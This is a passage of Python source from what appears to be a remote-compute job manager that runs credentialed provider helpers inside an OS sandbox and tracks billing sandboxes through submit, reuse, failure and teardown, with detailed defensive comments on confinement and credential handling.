        `-O` and `-q` ride along because both call sites had them; a caller
        assembling its own flags would be a third spelling to keep in sync.
        """
        target = f"{_safe_alias(alias)}:{remote}"
        pair = (local, target) if upload else (target, local)
        return ["scp", "-O", "-q", *pair]

    def _byoc(self, pid: str) -> dict:
        p = self._providers.get(pid)
        if p is None:
            raise ComputeError(
                f"byoc provider {pid!r} is not configured (no "
                f"skills/remote-compute-{pid}/provider.json found)",
                "not_found",
            )
        return p

    # --- concurrency ------------------------------------------------------
    def _live_count(self) -> int:
        # `states.is_live` rather than a local tuple: this list and the one the
        # rehydrating SQL used disagreed about `staging`, so a row left there
        # by a crash was reported by reconcile forever while occupying no slot.
        with self._lock:
            jobs = list(self._jobs.values())
        return sum(1 for job in jobs if self._still_live(job))

    def set_concurrency(self, kw: dict) -> dict:
        with self._lock:
            self._limit = int(kw["max_concurrent"])
        return {"live": self._live_count(), "limit": self._limit}

    def status(self, kw: dict) -> dict:
        return {
            "live": self._live_count(),
            "limit": self._limit,
            "daemon_live": True,
            "provider_caps": self.provider_caps(),
        }

    # --- byoc helper transport -------------------------------------------
    def _run_helper(
        self,
        prov: dict,
        op: str,
        req: dict,
        creds: dict,
        stage: Path,
        expect_confined: bool | None = None,
        timeout: float | None = None,
    ) -> dict:
        """Spawn the confined helper in oneshot mode for one op. The credential
        rides on the helper's stdin (never its environment); req/reply cross
        via the stage dir.

        ``expect_confined`` defaults to the manager's policy rather than to
        False: an op that does not ask for confinement has not established it,
        so leaving the default off silently downgraded every call site.
        """
        if expect_confined is None:
            expect_confined = self._require_confinement
        try:
            # What the op before this one answered in the same directory must not
            # be taken for the answer of a helper that dies without one. Through a
            # directory descriptor, O_NOFOLLOW throughout: a process a prior op's
            # helper left running can have put a symlink at any of these names, or
            # replaced the stage directory's own entry, since that helper's exit.
            _stage_unlink(stage, "reply.json")
            if op == "create":
                # Room for the id of the sandbox and for the answer, before anything is
                # paid for: the disk may be full by then. Blanks are neither of them.
                _stage_write(stage, "sandbox_id", b" " * 256)
                _stage_write(stage, "reply.json", b" " * 4096)
            _stage_write(
                stage,
                "req.json",
                json.dumps(
                    {**req, "stage": str(stage), "install_id": self._install_id}
                ).encode("utf-8"),
            )
        except OSError as exc:
            raise ComputeError(
                f"provider helper for op {op!r} could not be started: {exc}",
                indeterminate=False,
            ) from exc
        # Wrap in the OS boundary when this host can supply one. The helper's
        # own probe is what turns the wrapping into evidence: it checks from
        # inside, before it reads a credential, and exits 71 without acting if
        # the boundary does not hold. Asking for the check without supplying
        # the boundary would only make it kill itself, so the two travel
        # together.
        base = [
            sys.executable,
            "-I",
            _HELPER_MAIN,
            "oneshot",
            prov["provider_py"],
            op,
            str(stage),
        ]
        # The unconfined form, kept whatever happens: it is what a degraded
        # `auto` falls back to, and reconstructing it from a wrapped argv would
        # be a parsing trick waiting to be wrong.
        plain_argv = [*base, "1" if expect_confined else "0"]
        argv, confined = plain_argv, False
        if self._confinement_mode != "off":
            from openai4s.compute import docker_cli
            from openai4s.security import byoc_confinement

            docker = docker_cli.given_to(prov["provider_py"])
            try:
                argv = byoc_confinement.wrap(
                    [*base, "1"],
                    stage,
                    read_paths=tuple(
                        byoc_confinement.runtime_read_paths(
                            (str(Path(prov["provider_py"]).resolve().parent),)
                        )
                    ),
                    docker=docker,
                )
                confined = True
            except byoc_confinement.ConfinementUnavailable as exc:
                # `_confinement_gate` only guards submit, and `available()` now
                # runs a real self-test that can newly report unavailable at
                # wrap() time even after that gate passed (a cleared cache, a
                # backend that stopped working). Falling through to the plain
                # helper here would run the credential and the provider shim
                # unconfined despite `enforce`. Only `auto` may degrade; enforce
                # fails closed, on every op, not just submit.
                if self._confinement_mode == "enforce":
                    raise ComputeError(
                        f"provider helper for op {op!r} cannot run: "
                        f"{_CONFINEMENT_ENV}=enforce and no OS boundary could be "
                        f"established ({exc}); refusing to run unconfined",
                        "confinement_unavailable",
                        indeterminate=False,
                    )
                # `auto`: the documented visible degradation.
                argv = plain_argv
        # The child env is an allowlist, applied *before* exec -- see
        # `_helper_exec_env` for why the helper's own in-process scrub is not
        # enough. Built once and shared by every spawn below (the plain launch,
        # the wrapped one, and the unconfined rerun after exit 71), so no path
        # widens it. The prologue still drops the provider's secret_env_prefixes.
        env = _helper_exec_env(dict(os.environ), prov["meta"].get("secret_env") or ())
        spawn_env = env
        told: dict[str, str] = {}
        if confined:
            # The anchor the helper's own check compares against. It cannot be
            # obtained from inside the boundary, which is the point: the value
            # has to come from the side that is not confined. Synthesized here,
            # after filtering and for the wrapped spawn only, so an inherited
            # value can never stand in for it.
            from openai4s.security import byoc_confinement

            spawn_env = {
                **env,
                **byoc_confinement.probe_environment(),
                # The one folder that it may write in. The Modal SDK makes a temporary
                # file for every sandbox that it creates.
                **dict.fromkeys(("TMPDIR", "TMP", "TEMP"), str(stage)),
            }
            if docker:
                try:
                    told = docker_cli.confined_settings(env, stage)
                except OSError as exc:
                    raise ComputeError(
                        f"provider helper for op {op!r} could not be started: {exc}",
                        indeterminate=False,
                    ) from exc
                spawn_env.update(told)
        # A hard host-side deadline. The helper has its own poll budget, but a
        # wedged exec stream (or a provider SDK blocking on a socket) leaves it
        # with none — and a bare wait() would block the dispatcher forever.
        deadline = timeout if timeout is not None else self._HELPER_TIMEOUT_S
        proc = self._spawn_helper(argv, creds, spawn_env, deadline, op, stage)
        if own := told.get("DOCKER_CONFIG"):
            # Not kept as long as the stage: a `docker login` saves its password there.
            shutil.rmtree(own, ignore_errors=True)
        if proc.returncode == _EXIT_UNCONFINED and confined:
            # The host wrapped the helper and the helper looked from inside and
            # disagreed. It exits before reading the credential and before any
            # provider call, so nothing happened and there is nothing to
            # reconcile — which is what makes a retry safe here and nowhere
            # else in this module.
            if self._confinement_mode == "enforce":
                raise ComputeError(
                    f"provider helper for op {op!r} refused to run: the OS "
                    f"boundary this host applied did not hold when the helper "
                    f"checked it from inside, and "
                    f"{_CONFINEMENT_ENV}=enforce does not accept unconfined "
                    f"execution",
                    "confinement_unavailable",
                    indeterminate=False,
                )
            self._audit(
                "compute_confinement_degraded",
                op=op,
                detail="helper reported the applied boundary did not hold",
            )
            proc = self._spawn_helper(
                [*plain_argv[:-1], "0"], creds, env, deadline, op, stage
            )
        try:
            reply = json.loads(_stage_read(stage, "reply.json"))
        except (OSError, ValueError):
            # The helper died between doing the work and reporting it. It may
            # have created the sandbox, or submitted the job, or neither — and
            # this used to be classified `transient`, which _fail_submit read
            # as an explicit provider rejection and persisted as terminal
            # `failed`. A job the provider had already accepted then became
            # invisible: reconcile skips terminal rows, so it kept running and
            # kept billing with nothing left that would ever look for it.
            raise self._helper_error(
                stage,
                f"provider helper for op {op!r} exited (rc={proc.returncode}) "
                f"without a reply; the remote operation may or may not have "
                f"taken effect",
                "unknown_state",
                indeterminate=True,
            ) from None
        if not reply.get("ok"):
            # A written reply is the helper speaking for itself: it reached the
            # provider and the provider said no. That is a definite rejection —
            # *unless* the failure is transient, which is precisely the one whose
            # effect is uncertain: a `docker run` that timed out may already have
            # created a container. Inferring indeterminacy from the transient
            # kind is what keeps that container reconcilable instead of recording
            # a terminal `failed` over a resource that may still be billing. Only
            # the helper knows that it never got as far as that call, and then it
            # says `indeterminate: false`.
            kind = reply.get("kind") or "transient"
            error = self._helper_error(
                stage,
                reply.get("msg") or "provider op failed",
                kind,
                indeterminate=bool(reply.get("indeterminate", kind == "transient")),
            )
            error.not_started = reply.get("indeterminate") is False
            raise error
        return reply

    def _spawn_helper(
        self,
        argv: list[str],
        creds: dict,
        env: dict,
        deadline: float,
        op: str,
        stage: Path,
    ) -> Any:
        """One helper process, credential on stdin, under a hard deadline."""
        # Its own session, and on macOS that is part of the boundary rather than
        # process hygiene. Seatbelt's gate on reading another process's
        # environment block (`sysctl(KERN_PROCARGS2)`) is only enforced between
        # *different* sessions: measured on macOS 26.6, a confined helper in the
        # daemon's session recovered the daemon's exec-time environment -- and
        # any LLM key configured there -- with the profile's process-info denies
        # in place, and was refused once started in a session of its own. The
        # kernel worker relies on the same property (`PipeTransport`). bubblewrap
        # already gives the sandboxed child a new session on Linux.
        try:
            proc = subprocess.Popen(
                argv, stdin=subprocess.PIPE, env=env, start_new_session=True
            )
        except OSError as exc:
            raise ComputeError(
                f"provider helper for op {op!r} could not be started: {exc}",
                indeterminate=False,
            ) from exc
        proc.stdin.write((json.dumps({"op": "auth", **creds}) + "\n").encode("utf-8"))
        proc.stdin.close()
        try:
            proc.wait(timeout=deadline)
        except subprocess.TimeoutExpired:
            proc.kill()
            try:
                proc.wait(timeout=10)
            except subprocess.TimeoutExpired:
                pass
            raise self._helper_error(
                stage,
                f"provider helper for op {op!r} exceeded the {deadline}s host "
                f"deadline and was killed; the remote operation may or may not "
                f"have taken effect",
                "unknown_state",
                indeterminate=True,
            )
        return proc

    @staticmethod
    def _helper_error(
        stage: Path, msg: str, kind: str, *, indeterminate: bool
    ) -> ComputeError:
        """Build the error, carrying any sandbox the stage dir still names.

        ``_op_create`` writes ``stage/sandbox_id`` the instant the provider
        returns one — before the ownership read-back, before ``reply.json`` —
        precisely so a helper that dies mid-op still leaves the host able to
        name what it created. Nothing read that file, so a create that landed
        and then crashed produced an unnameable, unterminatable, billing
        sandbox. The helper removes the file again once it has *confirmed* the
        sandbox is gone, so its presence means "may still exist".
        """
        error = ComputeError(msg, kind, indeterminate=indeterminate)
        try:
            observed = _stage_read(stage, "sandbox_id").strip()
        except (OSError, ValueError):
            observed = ""
        if observed:
            error.sandbox_id = observed
            # A live resource we can name is never a clean rejection.
            error.indeterminate = True
        return error

    def _provider_creds(self, prov: dict) -> dict:
        """Collect the provider's declared secret env vars into the auth
        payload the helper reads from stdin. The provider.json's
        ``helperEnv``/``secret_env`` lists which env keys to forward.

        G-82: a declared secret the daemon's environment does not set may
        have been saved from Settings -> Compute through the credentials
        broker; the environment still wins (``compute/credentials.py``)."""
        from openai4s.compute import credentials

        keys = prov["meta"].get("secret_env") or []
        return credentials.collect(self._store, list(keys), os.environ)

    # --- submit -----------------------------------------------------------
    def submit(
        self,
        kw: dict,
        *,
        trusted_version_paths: dict[str, str] | None = None,
    ) -> dict:
        provider = kw["provider"]
        fam, rest = self._split(provider)
        self._refuse_if_full()
        # Validate caller input before creating the durable compute claim.  A
        # malformed request must not leave a staging row that recovery treats
        # as a live remote operation.
        self._resource_request(kw)
        if fam == "ssh":
            # Authorised in the manager, not only in `host_dispatch`. The one
            # `is_known_alias` call in the tree lived at `_m_compute_submit`, so
            # the guarantee held for exactly one door into this method and any
            # other caller -- a route, a test, a future adapter -- inherited
            # none of it. Checking here means the record a job is written from
            # was authorised, which is what lets the harvest and cancel paths
            # trust it later.
            return self._submit_ssh(self._named_destination(rest), kw)
        with _exchange_dir() as stage:
            try:
                return self._submit_byoc(
                    rest,
                    kw,
                    stage,
                    trusted_version_paths=trusted_version_paths,
                )
            finally:
                with _AT_WORK_LOCK:
                    _AT_WORK.pop(stage, None)

    def _stage_inputs(
        self,
        stage: Path,
        inputs: list | None,
        command: str,
        timeout_s: int,
        *,
        trusted_version_paths: dict[str, str] | None = None,
    ) -> Path:
        """Build the in.tar.gz the helper untars into the job's directory: the
        wrapper, the run.sh (command), and every staged input flat in the root."""
        work = stage / "work"
        work.mkdir()
        wrapper = (_TMPL_DIR / "wrapper.sh.tmpl").read_text("utf-8")
        run = (
            (_TMPL_DIR / "run.sh.tmpl")
            .read_text("utf-8")
            .replace("{{COMMAND}}", command)
        )
        (work / "_openai4s_wrapper.sh").write_text(wrapper, encoding="utf-8")
        (work / "run.sh").write_text(run, encoding="utf-8")
        for inp in inputs or []:
            if not isinstance(inp, dict):
                raise ComputeError(
                    "each staged input must be an object", "invalid_request"
                )
            version_id = str(inp.get("version_id") or "").strip()
            if version_id:
                trusted = (trusted_version_paths or {}).get(version_id)
                if not trusted:
                    raise ComputeError(
                        f"artifact input {version_id!r} was not resolved by the Host",
                        "invalid_request",
                    )
                src_path = Path(trusted).resolve()
                if not src_path.is_file():
                    raise ComputeError(
                        f"artifact input {version_id!r} has no frozen bytes",
                        "invalid_request",
                    )
                src = str(src_path)
            else:
                src = inp.get("src") or inp.get("remote_path")
            if not src:
                continue
            # A source that does not exist used to be skipped in silence, so
            # the job ran to completion against missing data and reported
            # success. Refusing here is the difference between a failed job
            # and a wrong result nobody questions.
            if not version_id:
                src_path = self._safe_local_path(
                    src, label="input src", must_exist=True
                )
            dst = _safe_stage_name(
                inp.get("dst_filename") or Path(src).name, label="input dst_filename"
            )
            shutil.copy2(src_path, work / dst)
        tgz = stage / "in.tar.gz"
        with tarfile.open(tgz, "w:gz") as tf:
            tf.add(work, arcname=".")
        return tgz

    def _submit_byoc(
        self,
        pid: str,
        kw: dict,
        stage: Path,
        *,
        trusted_version_paths: dict[str, str] | None = None,
    ) -> dict:
        from openai4s_compute_provider._constants import SANDBOX_GONE_KINDS

        prov = self._byoc(pid)
        self._confinement_gate(pid)
        creds = self._provider_creds(prov)
        input_versions = _declared_input_versions(kw.get("inputs"))
        # Parsed before the claim and admission: a malformed value must not
        # leave a staging row and a reservation nothing frees.
        timeout_s = int(kw.get("timeout_seconds") or 14400)
        spec = (kw.get("provider_params") or {}).get(pid) or {}
        if not isinstance(spec, dict):
            raise ComputeError(
                f"provider_params[{pid!r}] must be an object", "invalid_request"
            )
        min_run_s = max(1, min(MIN_RUN_S, timeout_s))
        if 0 < (lifetime := _sandbox_lifetime_s(spec)) < HARVEST_MARGIN_S + min_run_s:
            raise ComputeError(
                f"a sandbox with a lifetime of {lifetime} s has no time for this job: "
                f"the last {HARVEST_MARGIN_S} s are kept for collecting its files. "
                f"Give provider_params[{pid!r}] a timeout of at least "
                f"{HARVEST_MARGIN_S + min_run_s} s; nothing was submitted",
                "invalid_request",
            )
        self._refuse_duplicate(kw.get("idempotency_key"))
        admitted = self._resource_enabled(kw)
        extra: dict[str, Any] = {"egress": prov["meta"].get("egress")}
        # 1. stage the inputs. If one is missing, this is where it shows: the
        # job is on no record yet, and nothing has been paid for.
        self._stage_inputs(
            stage,
            kw.get("inputs"),
            kw["command"],
            timeout_s,
            trusted_version_paths=trusted_version_paths,
        )
        # 2. put the job on record, once it may go in.
        job_id, warm = self._claim_and_enter(pid, kw, input_versions, stage, min_run_s)
        workdir = _sandbox_workdir(job_id)
        if admitted:
            self._admit_resource(job_id, kw)
        # 3. create the sandbox, unless there is one, then submit.
        sid, gone = warm, False
        try:
            while True:
                sid = sid or self._create_sandbox(prov, job_id, spec, creds, stage)
                # The wrapper implements a watchdog that stops the job with
                # `harvest_margin_s` to spare so its outputs can still be
                # staged, and the helper forwards these straight through —
                # but nothing on the host ever produced them, so the
                # watchdog was never armed and a container could be
                # reclaimed mid-job, taking the results with it.
                deadline = self._sandbox_deadlines.get(pid)
                done_with = self._done_with(pid, sid)
                submit_req: dict[str, Any] = {
                    "sandbox_id": sid,
                    "workdir": workdir,
                    "clear": list(done_with.values()),
                    "timeout": timeout_s,
                    "harvest_margin_s": HARVEST_MARGIN_S,
                    "term_grace_s": TERM_GRACE_S,
                    # Half: a job that had just enough time when it was let in is
                    # not to be turned away for the seconds that its upload took.
                    "min_run_s": max(1, min_run_s // 2),
                }
                if deadline:
                    submit_req["sandbox_deadline_epoch"] = int(deadline)
                try:
                    self._run_helper(prov, "submit", submit_req, creds, stage)
                    self._cleared.update(done_with)
                    break
                except ComputeError as exc:
                    # The sandbox ended by itself, and this is how that
                    # shows. The job has certainly not started, so it goes to
                    # another one, unless this one was made for it. Any other
                    # failure stays with the sandbox it happened in: the job
                    # may be running there.
                    gone = (
                        not exc.indeterminate and exc.error_kind in SANDBOX_GONE_KINDS
                    )
                    if gone:
                        self._forget_sandbox(pid, sid)
                    elif exc.not_started and self._time_for_jobs(pid) < min_run_s:
                        refusal = self._worn_out_by_the_upload(
                            pid, sid, warm is None, exc
                        )
                        if self._is_destroyed(pid, sid):
                            sid = None
                        raise refusal from exc
                    if warm is None or not gone:
                        raise
                    self._event(
                        job_id,
                        "sandbox_replaced",
                        {
                            "sandbox_id": warm,
                            "kind": exc.error_kind,
                            "error": str(exc),
                        },
                    )
                    self._lost_sandbox[pid] = "", _WAS_NOT_USABLE
                    sid = warm = None
                    gone = False
        except BaseException as exc:
            # Without this the row stays at `staging` forever: no terminal
            # state, no event, and -- worse -- a sandbox the provider may
            # already be billing for, whose id lived only in the in-memory
            # `_sandboxes` map and vanished with the process. The ssh arm has
            # had this discipline since it was written (see `_submit_ssh`);
            # the byoc arm never did.
            #
            # A definite refusal comes before the launch. If the sandbox was
            # there before this job, nothing of the job is left in it, and to
            # name it here would hold a slot for a job that never started.
            refused = isinstance(exc, ComputeError) and not exc.indeterminate
            if refused:
                _SENT_TO[job_id] = ""
            self._fail_submit(
                job_id,
                exc,
                provider=f"byoc:{pid}",
                sandbox_id=None if warm and refused else sid,
                workdir=workdir,
                nothing_left=gone,
            )
            if sid is not None:
                self._ended_with_sandbox(pid, sid, job_id)
            raise
        lost = self._lost_sandbox.pop(pid, None)
        if lost is not None:
            extra["system_note"] = (
                f"The sandbox that earlier jobs ran in {lost[1]}, so this job runs in "
                f"a new one. Nothing that was installed or left in the old one is there."
            )
            if lost[1] == _WAS_NOT_USABLE:
                extra["system_note"] += (
                    " Call .result() on the earlier jobs before you submit any of "
                    "them again."
                )
        # The sandbox id is the receipt — what reconcile/terminate need to reach
        # this work after a restart, and what stops an orphaned sandbox from
        # billing unnoticed. Persist it to the ledger BEFORE memory believes the
        # job is cleanly running (ledger-before-memory, as `_commit_terminal`),
        # and do not swallow a dropped write: a live sandbox reported as clean
        # `running` over a `staging` row with no receipt is the exact orphan the
        # failure path was already hardened against.
        unrecorded = ""
        if admitted and not self._bind_and_start_resource(job_id, sid):
            unrecorded = "resource admission could not be started"
        elif not self._persist_receipt(
            job_id,
            status=states.RUNNING,
            sandbox_id=sid,
            receipt=sid,
            submitted_at=_now_ms(),
        ):
            unrecorded = "the receipt could not be persisted"
        if unrecorded:
            answer = self._degrade_submit_to_indeterminate(
                job_id,
                provider=f"byoc:{pid}",
                sandbox_id=sid,
                workdir=workdir,
                reason=f"submit succeeded but {unrecorded}",
                extra_return=extra,
            )
        else:
            with self._lock:
                self._jobs[job_id] = {
                    "job_id": job_id,
                    "provider": f"byoc:{pid}",
                    "sandbox_id": sid,
                    "workdir": workdir,
                    "status": "running",
                    "outputs": kw.get("outputs"),
                    "input_versions": input_versions,
                    "creds": bool(creds),
                }
            self._event(job_id, "submitted", {"sandbox_id": sid})
            answer = {
                "job_id": job_id,
                "status": "running",
                "concurrency": {"live": self._live_count(), "limit": self._limit},
                **extra,
            }
        if self._ended_with_sandbox(pid, sid, job_id):
            # Not sent again: it may have run for a while.
            answer["status"] = self._jobs[job_id]["status"]
            answer["concurrency"]["live"] = self._live_count()
            answer["system_note"] = (
                "The sandbox this job was sent to was destroyed at the same "
                "time, by a cancel or a close of something else in it, so the "
                "job is over. Submit it again if it is still wanted."
            )
        return answer

    def _done_with(self, pid: str, sandbox_id: str) -> dict[str, str]:
        """The directories in a sandbox that nobody needs any more, by their job.

        One is kept until its job is over on record: until then, whoever asks about
        the job next collects its files from there. After that the next submit clears
        it away, or a sandbox that is used all day would fill up. Except for one with
        :meth:`_unfetched` work in it, which only another job can fetch.

        The helper refuses a submit that names any other place, so one that a record
        has from somewhere else is not passed on.
        """
        try:
            rows = self._on_record_in(pid, sandbox_id)
        except Exception:  # noqa: BLE001 - it takes up room, and no more than that
            return {}
        return {
            row["job_id"]: row["workdir"]
            for row in rows
            if row["workdir"] == _sandbox_workdir(row["job_id"])
            and states.is_terminal(row["status"])
            and row["job_id"] not in self._cleared
            and not self._unfetched(row)
        }

    @staticmethod
    def _unfetched(row: dict) -> bool:
        """Whether a job that is over may have done work that nobody has got.

        It left no exit code. Or nothing of it arrived, not even its logs, because its
        archive could not be made or was refused. Or a time limit stopped it, and what
        it had saved to go on from may lie beside ``out/``. Or its command exited with 0
        and what it had promised was not in there: that may lie beside it too. If the
        command failed, a missing file is no surprise, and a script may fail many times
        until it works. Its directories are not kept.
        """
        if row["exit_code"] is None:
            return row["termination_reason"] == states.REASON_NO_EXIT_CODE
        if not row["artifact_manifest"] or row["status"] == states.TIMED_OUT:
            return True
        unverified = row["termination_reason"] == states.REASON_OUTPUTS_UNVERIFIED
        return row["exit_code"] == 0 and unverified

    def _say_where_it_is(self, result: dict, row: dict) -> None:
        """Tell whoever asks for a sandbox job how to get what did not arrive."""
        known = row | result
        reason = str(known.get("reason") or "")
        if not known.get("workdir") or _FILES_GONE in reason:
            return  # it had none of its own, or somebody looked and it is not there
        if not self._unfetched(known):
            return
        if known["exit_code"] is None and not reason.startswith(
            _NOTHING_LEFT["processes"]
        ):
            return  # nothing is left there, or nobody knows
        pid, sandbox_id = row["provider"].split(":", 1)[1], row["sandbox_id"]
        if self._is_destroyed(pid, sandbox_id):
            return
        try:
            notes = [
                str(each["reason"] or "").removeprefix(_HARVEST_PENDING)
                for each in self._on_record_in(pid, sandbox_id)
            ]
        except Exception:  # noqa: BLE001 - the outcome matters more than the hint
            notes = []
        if any(
            note.startswith((_SANDBOX_UNKNOWN, _NOTHING_LEFT["sandbox"]))
            for note in notes
        ):
            return
        # Only a job that gets in there can fetch it. The next one does not once this
        # manager has no sandbox to reuse, or one without time, which it destroys first.
        time_left = self._time_for_jobs(pid) - MIN_RUN_S
        if (
            self._sandboxes.get(pid) != sandbox_id
            or _FILES_ELSEWHERE in reason
            or any(note.startswith(_SANDBOX_STOPPED) for note in notes)
        ):
            way_out = (
                "no other job of yours is sent there, so copy it with the provider's own "
                "tools (`docker cp`)"
            )
        elif time_left < 60:
            way_out = (
                "the next job is likely to destroy that, because hardly any time is left "
                "in there, so copy it before with the provider's own tools (`docker cp`)"
            )
        else:
            by_then = (
                f", if it is submitted within {int(time_left // 60)} min"
                if time_left < math.inf
                else ""
            )
            way_out = (
                f"another job there can copy what you need of it into its own "
                f"out/{by_then}; use `cp -rL`, since an archive with a link in it is "
                f"refused, as is one that is too large"
            )
        result["hint"] = (
            f"what the job wrote is still in its sandbox, in {row['workdir']}, for as "
            f"long as that runs: {way_out}"
        )

    def _create_sandbox(
        self, prov: dict, job_id: str, spec: Any, creds: dict, stage: Path
    ) -> str:
        """Create the sandbox that this job, and the ones after it, will run in."""
        pid = prov["id"]
        lifetime = _sandbox_lifetime_s(spec)
        tags = {
            "openai4s-session": self._install_id,
            "openai4s-job": job_id,
        }
        rep = self._run_helper(
            prov,
            "create",
            {"spec": spec, "tags": tags, "app_name": "openai4s"},
            creds,
            stage,
            expect_confined=False,
        )
        sandbox_id: str = rep["sandbox_id"]
        there = (self._install_id, pid, sandbox_id)
        # Stamp the container's expiry the moment it exists, so a later job
        # reusing it inherits the time already spent.
        with _AT_WORK_LOCK, self._lock:
            _DESTROYED_SANDBOXES.discard(there)
            _SENT_TO[job_id] = sandbox_id
            _AT_WORK[stage] = there
            self._sandboxes[pid] = sandbox_id
            if lifetime > 0:
                self._sandbox_deadlines[pid] = time.time() + lifetime
            else:
                self._sandbox_deadlines.pop(pid, None)
        return sandbox_id

    def _ended_with_sandbox(self, pid: str, sandbox_id: str, job_id: str) -> bool:
        """Whether a sandbox was destroyed while this job was on its way into it.

        A stop ends the jobs it finds on record in the sandbox it destroys. One
        that was still being submitted is not among them until its receipt is
        written, so whoever writes that has to look, in this order: the stop
        notes the sandbox first and reads the record after. The other jobs are
        left to it. It knows which of them somebody had asked to cancel.
        """
        if not self._is_destroyed(pid, sandbox_id):
            return False
        try:
            self._end_jobs_in(pid, sandbox_id, only=job_id)
        except Exception:  # noqa: BLE001 - it stays live, and the next stop ends it
            pass
        return True

    def _is_destroyed(self, pid: str, sandbox_id: str) -> bool:
        """Whether a provider confirmed that it destroyed this sandbox."""
        return (self._install_id, pid, sandbox_id) in _DESTROYED_SANDBOXES

    def _claim_and_enter(
        self,
        pid: str,
        kw: dict,
        input_versions: list[str],
        stage: Path,
        min_run_s: int,
    ) -> tuple[str, str | None]:
        """Put the job on record, and name the sandbox that it may reuse, if any.

        Not one that somebody else has destroyed, on the page for instance. If a
        stop is at work on it, only its end tells: until then the sandbox may be
        there, and one beside it would be paid for as well. So the job waits, as
        it does for another one that is on its way in.

        Nor one with less than ``min_run_s`` left until the wrapper would stop the
        job. That one is destroyed first, see :meth:`_destroy_worn_out`.

        It is on no record until then. Whoever stops the turn stops it too, and
        nothing of it is left when it has waited in vain, its key included.
        """
        patience = time.monotonic() + self._CANCEL_TIMEOUT_S
        while True:
            # Asked before each look: to pack the inputs may have taken minutes.
            if self._turn_stopped():
                raise ComputeError(_STOPPED_FIRST, indeterminate=False)
            with _AT_WORK_LOCK:
                sandbox_id = self._sandboxes.get(pid)
                if sandbox_id and self._is_destroyed(pid, sandbox_id):
                    self._forget_sandbox(pid, sandbox_id)
                    self._lost_sandbox.setdefault(pid, ("", "is gone"))
                    sandbox_id = None
                lost = self._lost_sandbox.get(pid, ("", ""))[0]
                there = (self._install_id, pid, sandbox_id or lost)
                free = there not in [at for who, at in _AT_WORK.items() if who != stage]
                worn_out = sandbox_id and self._time_for_jobs(pid) < min_run_s
                if free:
                    # Asked again: the job it waited for counts too.
                    self._refuse_if_full()
                    if there[2]:
                        # Said before the lock is given up. Another job that comes
                        # now waits, also for the sandbox that is still to come.
                        _AT_WORK[stage] = there
                if free and not worn_out:
                    job_id = self._claim(
                        f"byoc:{pid}",
                        kw.get("idempotency_key"),
                        kw.get("outputs"),
                        input_versions,
                    )
                    if sandbox_id:
                        _SENT_TO[job_id] = sandbox_id
                    return job_id, sandbox_id
            if free and sandbox_id:
                self._destroy_worn_out(pid, sandbox_id)
                continue
            if time.monotonic() > patience:
                raise ComputeError(
                    f"sandbox {there[2]!r} is being stopped, or another job is "
                    f"being sent to it, and that is not over yet; nothing was "
                    f"submitted, try again later",
                    indeterminate=False,
                )
            time.sleep(0.2)

    def _time_for_jobs(self, pid: str) -> float:
        """How long a job could run in the warm sandbox of a provider, in seconds."""
        deadline = self._sandbox_deadlines.get(pid)
        return deadline - HARVEST_MARGIN_S - time.time() if deadline else math.inf

    def _destroy_worn_out(self, pid: str, sandbox_id: str) -> None:
        """Destroy a sandbox that has no time left for the next job.

        Before the new one is created, or both would be paid for. If a job in there
        has not been collected, its files would go with the sandbox, and that is not
        for the submit of another job to decide. Then, and if the provider does not
        confirm, this raises, and nothing was submitted. If the sandbox has ended
        already, nothing is left to lose or to destroy.
        """
        from openai4s_compute_provider._constants import SANDBOX_GONE_KINDS

        def refused(why: str) -> ComputeError:
            return ComputeError(
                f"sandbox {sandbox_id!r} is near the end of its lifetime and has no "
                f"time for this job, but {why}. Nothing was submitted",
                "reuse_window_exhausted",
                indeterminate=False,
            )

        waiting = [job["job_id"] for job in self._live_jobs_in(pid, sandbox_id)]
        if waiting and not self._is_listed(pid, sandbox_id):
            self._lost_sandbox[pid] = sandbox_id, _WAS_NOT_USABLE
            self._forget_sandbox(pid, sandbox_id)
            return
        if waiting:
            raise refused(
                f"what {', '.join(waiting)} does or did in there has not been "
                f"collected. Call .result() until that job has ended, or cancel it, "
                f"then submit this one again"
            )
        # Said while the sandbox still has its place, see `_claim_and_enter`.
        self._lost_sandbox[pid] = (
            sandbox_id,
            "was near the end of its lifetime and has been destroyed",
        )
        try:
            self._terminate_sandbox(pid, sandbox_id)
        except Exception as exc:  # noqa: BLE001 - whatever it was, no confirmation
            gone = isinstance(exc, ComputeError) and (
                not exc.indeterminate and exc.error_kind in SANDBOX_GONE_KINDS
            )
            if not gone and not self._is_destroyed(pid, sandbox_id):
                raise refused(
                    f"the provider did not confirm that it was destroyed, and a new "
                    f"one beside it would be paid for as well: {exc}. Submit this "
                    f"job again, or call close()"
                ) from exc
            if gone and not self._is_destroyed(pid, sandbox_id):
                self._lost_sandbox[pid] = (
                    sandbox_id,
                    "was near the end of its lifetime, and the provider does not know "
                    "it, so it was removed or may still be running and billing",
                )
            self._forget_sandbox(pid, sandbox_id)
        finally:
            if self._sandboxes.get(pid) == sandbox_id:
                self._lost_sandbox.pop(pid, None)

    def _worn_out_by_the_upload(
        self, pid: str, sandbox_id: str, made_for_it: bool, exc: ComputeError
    ) -> ComputeError:
        """How to refuse a job whose sandbox has no time left once it is uploaded.

        A sandbox that earlier jobs have used is replaced by the next submit. One that
        was created for this job is destroyed here: no other job has been in there, none
        has time to run in it, and it would go on billing. On record as a job that may
        be running, this one would hold a slot and keep the next one out, for something
        that has certainly not started.
        """
        if not made_for_it:
            return ComputeError(
                f"{_NO_TIME_LEFT}{exc}", exc.error_kind, indeterminate=False
            )
        try:
            self._terminate_sandbox(pid, sandbox_id)
        except Exception as error:  # noqa: BLE001 - whatever it was, no confirmation
            if not self._is_destroyed(pid, sandbox_id):
                unconfirmed = ComputeError(
                    f"{_NO_TIME_AND_STILL_THERE}{error}",
                    exc.error_kind,
                    indeterminate=True,
                )
                unconfirmed.sandbox_id = sandbox_id
                return unconfirmed
        return ComputeError(
            f"{_NO_TIME_IN_A_NEW_ONE}{exc}", "invalid_request", indeterminate=False
        )

    def _is_listed(self, pid: str, sandbox_id: str) -> bool:
        """Whether the provider still has this sandbox. It does, unless it says so
        itself: one that is given up while it is there goes on billing."""
        prov = self._byoc(pid)
        try:
            with _exchange_dir() as stage:
                reply = self._run_helper(
                    prov,
                    "reconcile",
                    {},
                    self._provider_creds(prov),
                    stage,
                    timeout=self._CANCEL_TIMEOUT_S,
                )
            return sandbox_id in [one["sandbox_id"] for one in reply["sandboxes"]]
        except Exception:  # noqa: BLE001 - no answer, or none that says it
            return True

    def _forget_sandbox(self, pid: str, sandbox_id: str) -> None:
        """Stop reusing this sandbox, unless a later one has taken its place."""
        with self._lock:
